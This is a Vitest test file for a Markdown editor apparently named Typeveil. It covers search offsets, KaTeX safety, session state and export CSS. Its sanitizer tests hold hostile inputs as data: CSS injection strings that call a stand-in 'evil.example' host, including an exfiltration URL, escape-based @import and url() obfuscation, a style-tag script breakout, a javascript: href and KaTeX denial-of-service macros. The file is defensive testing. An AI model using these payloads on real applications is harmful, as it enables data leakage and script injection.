import { describe, expect, it } from 'vitest';
import {
  sanitizeCustomCssStrict,
  sanitizeExportStylesheetText,
} from '../../src/bridge/tauri-api';
import { renderLatexSafe } from '../../src/editor/math-plugin';
import { findLiteralSpans } from '../../src/editor/search-highlight';
import { DocSessionStore } from '../../src/store/doc-session';
import { buildExportStylesheetText } from '../../src/styles/export-styles';

describe('Phase 2 & 3 core contracts', () => {
  it('matches literal search spans with Unicode-safe case-insensitive offsets', () => {
    expect(findLiteralSpans('Typeveil App typeveil', 'typeveil', false)).toEqual([
      { start: 0, end: 8 },
      { start: 13, end: 21 },
    ]);
    expect(findLiteralSpans('Typeveil App typeveil', 'typeveil', true)).toEqual([
      { start: 13, end: 21 },
    ]);
    // Turkish dotted İ expands under .toLowerCase(); direct RegExp match must keep exact UTF-16 offset 1..2!
    expect(findLiteralSpans('İxZ', 'x', false)).toEqual([{ start: 1, end: 2 }]);
    expect(findLiteralSpans('aaaa', 'aa', false)).toEqual([
      { start: 0, end: 2 },
      { start: 2, end: 4 },
    ]);
  });

  it('renders KaTeX safely with trust=false and supports standalone MathML output', async () => {
    const mathml = await renderLatexSafe('E = mc^2', false, 'mathml');
    expect(mathml.ok).toBe(true);
    expect(mathml.html).toContain('<math');

    const untrusted = await renderLatexSafe('\\href{javascript:alert(1)}{click}', false);
    expect(untrusted.html).not.toContain('<a ');
    expect(untrusted.html).not.toContain('href=');

    // KaTeX DoS bounds: maxSize caps huge rules to 20em and maxExpand rejects recursive macros
    const hugeRule = await renderLatexSafe('\\rule{999999em}{999999em}', false);
    expect(hugeRule.html).toContain('border-right-width:20em');
    expect(hugeRule.html).not.toContain('width:999999em');
    const recursiveMacro = await renderLatexSafe('\\def\\a{\\a}\\a', false);
    expect(recursiveMacro.html).toContain('katex-error');
  });

  it('sanitizes multiline/minified CSS while preserving base64 // fonts and rejecting backslash escape obfuscation', () => {
    const minified =
      '@import\n url("https://evil.example/a.css");.u标题{--paper-bg:#faf8f5;background:url(\n https://evil.example/x.png\n);background-image:image-set("https://evil.example/2x.png" 2x);src:url("data:font/woff2;base64,AAAA//8=")}</STYLE><script>window.pwned=1;</script>';
    const clean = sanitizeCustomCssStrict(minified);
    expect(clean).toContain('.u标题{--paper-bg:#faf8f5;');
    expect(clean).toContain('data:font/woff2;base64,AAAA//8=');
    expect(clean.toLowerCase()).not.toContain('</style');
    expect(clean.toLowerCase()).not.toContain('@import');
    expect(clean.toLowerCase()).not.toContain('image-set');
    expect(clean).not.toContain('https://evil.example');

    expect(() => sanitizeCustomCssStrict('@\\69 mport "https://evil.example/x.css";')).toThrow();

    // Blocks CSS <bad-string-token> newline desync, single-pass @import reconstruction, SVG data URI, and export escapes
    const badStringCss =
      '.a{content:"\n}\nbody{background:url(https://evil.example/exfil.png);color:#222;}';
    const cleanedBadStr = sanitizeCustomCssStrict(badStringCss);
    expect(cleanedBadStr).not.toContain('https://evil.example');

    const reconstructed =
      'u@import "";rl(https://evil.example/p.png);@im@import "";port "https://evil.example/c.css";';
    const cleanedRecon = sanitizeCustomCssStrict(reconstructed);
    expect(cleanedRecon).not.toContain('url(');
    expect(cleanedRecon.toLowerCase()).not.toContain('@import');

    const svgDataCss =
      'body{background:url("data:image/svg+xml;base64,PHN2Zz4=");color:#111;} .ok{background:url("data:image/png;base64,iVBORw0KGgo=");}';
    const cleanedSvg = sanitizeCustomCssStrict(svgDataCss);
    expect(cleanedSvg).not.toContain('svg+xml');
    expect(cleanedSvg).toContain('data:image/png;base64,iVBORw0KGgo=');

    const exportEscape = sanitizeExportStylesheetText(
      'body{background:u\\72 l(https://evil.example/e.png);}',
    );
    expect(exportEscape).not.toContain('https://evil.example');
    expect(exportEscape).not.toContain('url(');
  });

  it('tracks focus/typewriter toggles and deduplicates recent files up to 10 items', () => {
    const store = new DocSessionStore('# Test\n');
    expect(store.getState().focusMode).toBe(false);
    store.toggleFocusMode();
    expect(store.getState().focusMode).toBe(true);

    store.toggleTypewriterMode();
    expect(store.getState().typewriterMode).toBe(true);

    for (let i = 1; i <= 12; i++) {
      store.loadOpenedDocument({
        path: `/notes/doc-${i}.md`,
        dirPath: '/notes',
        docToken: `tok-${i}`,
        content: `# Doc ${i}\n`,
        eol: 'LF',
        hasBom: false,
        mtimeMs: 1000 + i,
        byteLen: 10,
        lineCount: 2,
      });
    }
    expect(store.getState().recentFiles).toHaveLength(10);
    expect(store.getState().recentFiles[0]).toBe('/notes/doc-12.md');
  });

  it('caps literal search matches and builds standalone export CSS without desktop chrome or KaTeX fonts', () => {
    expect(findLiteralSpans('a'.repeat(50), 'a', false, 12)).toHaveLength(12);

    const exportedCss = buildExportStylesheetText('night');
    expect(exportedCss).toContain('.typeveil-prosemirror');
    expect(exportedCss).toContain("data-theme='night'");
    expect(exportedCss).not.toContain('.titlebar-win');
    expect(exportedCss).not.toContain('.folder-drawer');
    expect(exportedCss).not.toContain('@font-face');
  });
});
